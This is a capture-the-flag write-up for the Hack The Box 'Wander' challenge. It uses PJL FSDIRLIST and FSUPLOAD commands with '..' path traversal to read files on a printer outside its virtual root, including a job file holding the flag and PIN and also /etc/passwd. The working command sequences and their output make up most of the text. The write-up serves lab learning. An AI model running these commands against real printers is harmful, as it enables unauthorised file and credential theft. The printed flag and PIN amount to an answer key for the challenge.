# Wander :  Writeup

## Challenge
HTB "Wander" (Easy). A web server manages a printer; recover the PIN needed to unlock it.

## Reconnaissance
The landing page is a Bootstrap dashboard. The only functional control is `/jobs`, which renders a form:

```html
<form action="printer" method="post">
  <input type="text" placeholder="@PJL INFO ID" name="pjl">
  <input type="submit" value="Send"/>
</form>
```

Submitting `@PJL INFO ID` returns `HTB Printer`, confirming the backend executes PJL commands verbatim.

## Exploitation

### 1. Directory listing
PJL supports `FSDIRLIST`:
```
@PJL FSDIRLIST NAME="0:/" ENTRY=1 COUNT=100
```
Output:
```
. TYPE=DIR
.. TYPE=DIR
PJL TYPE=DIR
PostScript TYPE=DIR
saveDevice TYPE=DIR
webServer TYPE=DIR
```

### 2. Path traversal
`0:/` is a virtual root, but `..` segments are honored. Listing the parent:
```
@PJL FSDIRLIST NAME="0:/../../" ENTRY=1 COUNT=200
```
Output:
```
etc TYPE=DIR
conf TYPE=DIR
home TYPE=DIR
rw TYPE=DIR
tmp TYPE=DIR
csr_misc TYPE=DIR
printer TYPE=DIR
```

### 3. Locate the job file
```
@PJL FSDIRLIST NAME="0:/../../home/default" ENTRY=1 COUNT=200
```
Output:
```
. TYPE=DIR
.. TYPE=DIR
readyjob TYPE=FILE SIZE=457
```

### 4. Read the file
```
@PJL FSUPLOAD FORMAT:BINARY NAME="0:/../../home/default/readyjob" OFFSET=0 SIZE=1000
```
Returns a full PJL job:
```
@PJL COMMENT FLAG = "HTB{w4lk_4nd_w0nd3r}"
@PJL JOB NAME = "JetDirect Boot Job"
@PJL SET USERNAME="default"
@PJL SET HOLDKEY="8214"
...
```

## Flag
`HTB{w4lk_4nd_w0nd3r}`

## Notes
- The PIN (HOLDKEY) is `8214`.
- Arbitrary file read was also confirmed via `/etc/passwd`.
- No authentication, no rate limiting, and no command allowlisting were present.
